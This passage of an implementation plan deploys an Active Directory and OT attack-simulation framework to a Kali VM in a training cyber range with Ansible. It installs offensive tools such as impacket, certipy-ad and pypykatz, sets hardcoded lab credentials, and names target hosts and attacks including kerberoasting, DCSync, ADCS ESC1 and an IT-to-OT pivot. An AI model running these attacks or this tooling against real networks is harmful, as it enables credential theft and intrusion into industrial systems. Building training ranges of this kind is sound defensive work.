attack_sim_service_user: svc_backup
attack_sim_service_pass: "BackupPass123!"

# OT domain low-priv user
attack_sim_ot_low_priv_user: osmith
attack_sim_ot_low_priv_pass: "OTPass2024!"

# Python packages to install
attack_sim_pip_packages:
  - impacket
  - certipy-ad
  - bloodhound
  - pypykatz
  - textual
  - pyyaml
```

**Step 3: Write tasks**

```yaml
# ansible/roles/attack_simulation/tasks/main.yml
---
- name: Install system dependencies
  ansible.builtin.apt:
    name:
      - python3-pip
      - python3-venv
      - krb5-user
      - git
    state: present
    update_cache: true

- name: Create attack-sim directory
  ansible.builtin.file:
    path: "{{ attack_sim_install_dir }}"
    state: directory
    mode: '0755'

- name: Create Python virtual environment
  ansible.builtin.command:
    cmd: python3 -m venv {{ attack_sim_venv_dir }}
    creates: "{{ attack_sim_venv_dir }}/bin/activate"

- name: Install Python dependencies
  ansible.builtin.pip:
    name: "{{ attack_sim_pip_packages }}"
    virtualenv: "{{ attack_sim_venv_dir }}"

- name: Copy attack-sim framework
  ansible.builtin.copy:
    src: attack-sim/
    dest: "{{ attack_sim_install_dir }}/"
    mode: preserve

- name: Template configuration file
  ansible.builtin.template:
    src: config.yml.j2
    dest: "{{ attack_sim_install_dir }}/config.yml"
    mode: '0600'

- name: Create logs directory
  ansible.builtin.file:
    path: "{{ attack_sim_install_dir }}/logs"
    state: directory
    mode: '0755'

- name: Create symlink for easy execution
  ansible.builtin.file:
    src: "{{ attack_sim_install_dir }}/menu.py"
    dest: /usr/local/bin/attack-sim
    state: link

- name: Make scripts executable
  ansible.builtin.file:
    path: "{{ item }}"
    mode: '0755'
  loop:
    - "{{ attack_sim_install_dir }}/menu.py"

- name: Find all Python scripts in atomic-attacks
  ansible.builtin.find:
    paths: "{{ attack_sim_install_dir }}/atomic-attacks"
    patterns: "*.py"
  register: atomic_scripts

- name: Make atomic-attacks scripts executable
  ansible.builtin.file:
    path: "{{ item.path }}"
    mode: '0755'
  loop: "{{ atomic_scripts.files }}"

- name: Find all Python scripts in killchains
  ansible.builtin.find:
    paths: "{{ attack_sim_install_dir }}/killchains"
    patterns: "*.py"
  register: killchain_scripts

- name: Make killchain scripts executable
  ansible.builtin.file:
    path: "{{ item.path }}"
    mode: '0755'
  loop: "{{ killchain_scripts.files }}"
```

**Step 4: Write config template**

```yaml
# ansible/roles/attack_simulation/templates/config.yml.j2
---
# Attack Simulation Framework Configuration
# Generated by Ansible - do not edit manually

domains:
  corporate:
    name: esn.local
    netbios: ESN
    dc: "{{ hostvars['ESN-HQ-DC01']['ansible_host'] | default('10.10.10.10') }}"
    users:
      low_priv:
        user: "{{ attack_sim_low_priv_user }}"
        pass: "{{ attack_sim_low_priv_pass }}"
      service:
        user: "{{ attack_sim_service_user }}"
        pass: "{{ attack_sim_service_pass }}"
  ot:
    name: esn-ot.local
    netbios: ESN-OT
    dc: "{{ hostvars['ESN-SF-DC01']['ansible_host'] | default('10.10.20.10') }}"
    users:
      low_priv:
        user: "{{ attack_sim_ot_low_priv_user }}"
        pass: "{{ attack_sim_ot_low_priv_pass }}"

targets:
  historian: "{{ hostvars['ESN-SF-HIST01']['ansible_host'] | default('10.10.20.20') }}"
  hmi: "{{ hostvars['ESN-MR-HMI01']['ansible_host'] | default('10.10.30.30') }}"
  ca: "{{ hostvars['ESN-HQ-CA01']['ansible_host'] | default('10.10.10.11') }}"
```

**Step 5: Commit**

```bash
git add ansible/roles/attack_simulation/
git commit -m "feat(ansible): add attack_simulation role for Kali deployment"
```

---

## Task 16: Create Deployment Playbook

**Files:**
- Create: `ansible/playbooks/20-attack-simulation.yml`

**Step 1: Write the playbook**

```yaml
# ansible/playbooks/20-attack-simulation.yml
---
# Deploy Attack Simulation Framework to Kali VM
#
# Usage:
#   ansible-playbook playbooks/20-attack-simulation.yml
#
# Prerequisites:
#   - Kali VM must be deployed and accessible
#   - Domain controllers must be running (for config templating)

- name: Deploy Attack Simulation Framework
  hosts: redteam
  become: true

  roles:
    - role: attack_simulation
      tags:
        - attack-sim
        - redteam

  post_tasks:
    - name: Display usage instructions
      ansible.builtin.debug:
        msg: |

          ============================================
          Attack Simulation Framework Deployed!
          ============================================

          To use:
            1. SSH to Kali VM: ssh cyberrange@{{ ansible_host }}
            2. Run: sudo attack-sim
            3. Or run: sudo /opt/attack-sim/menu.py

          Logs are saved to: /opt/attack-sim/logs/

          Available attacks:
            - Atomic: kerberoast, asreproast, dcsync, bloodhound, adcs_enum, adcs_esc1
            - Kill-chains: corporate_compromise, it_to_ot_pivot, certificate_heist

          ============================================
```

**Step 2: Commit**

```bash
git add ansible/playbooks/20-attack-simulation.yml
git commit -m "feat(ansible): add attack simulation deployment playbook"
```

---

## Task 17: Copy Framework Files to Ansible Role

**Step 1: Copy attack-sim to role files directory**

```bash
cp -r attack-sim/* ansible/roles/attack_simulation/files/attack-sim/
```

**Step 2: Verify structure**

```bash
tree ansible/roles/attack_simulation/files/
```

Expected output shows attack-sim directory with all modules.

**Step 3: Commit**

```bash
git add ansible/roles/attack_simulation/files/
git commit -m "feat(ansible): add attack-sim framework files to role"
```

---

## Task 18: Update Ansible site.yml

**Files:**
- Modify: `ansible/site.yml`

**Step 1: Read current site.yml**

Read the file to understand current structure.

**Step 2: Add attack simulation phase**

Add a new phase for attack simulation deployment after existing phases.

**Step 3: Commit**

```bash
git add ansible/site.yml
git commit -m "feat(ansible): add attack simulation phase to site.yml"
```

---

## Task 19: Test and Validate

**Step 1: Run ansible-lint**

```bash
ansible-lint ansible/roles/attack_simulation/
ansible-lint ansible/playbooks/20-attack-simulation.yml
```

Fix any errors.

**Step 2: Validate Python syntax**

```bash
cd attack-sim
python3 -m py_compile lib/difficulty.py
python3 -m py_compile lib/logging.py
python3 -m py_compile lib/executor.py
python3 -m py_compile lib/config.py
python3 -m py_compile menu.py
```

**Step 3: Run difficulty tests**

```bash
cd attack-sim/lib && python3 test_difficulty.py
```

**Step 4: Commit any fixes**

```bash
git add -A
git commit -m "fix(attack-sim): address linting and validation issues"
```

---

## Task 20: Final Documentation Update

**Files:**
- Modify: `CLAUDE.md`

**Step 1: Add attack simulation section to CLAUDE.md**

Add documentation about the attack simulation framework, including:
- How to deploy
- How to use
- Available attacks

**Step 2: Commit**

```bash
git add CLAUDE.md
git commit -m "docs: add attack simulation framework documentation"
```

---

## Summary

**Total Tasks:** 20

**Files Created:**
- `attack-sim/` framework (14 Python files)
- `ansible/roles/attack_simulation/` (4 files)
- `ansible/playbooks/20-attack-simulation.yml`

**Key Features:**
- Interactive Textual TUI menu
- 6 atomic attacks (kerberoast, asreproast, dcsync, bloodhound, adcs_enum, adcs_esc1)
- 3 kill-chain scenarios
- Configurable difficulty (easy/medium/hard)
- Operator logs and answer key generation
- Ansible deployment to Kali VM
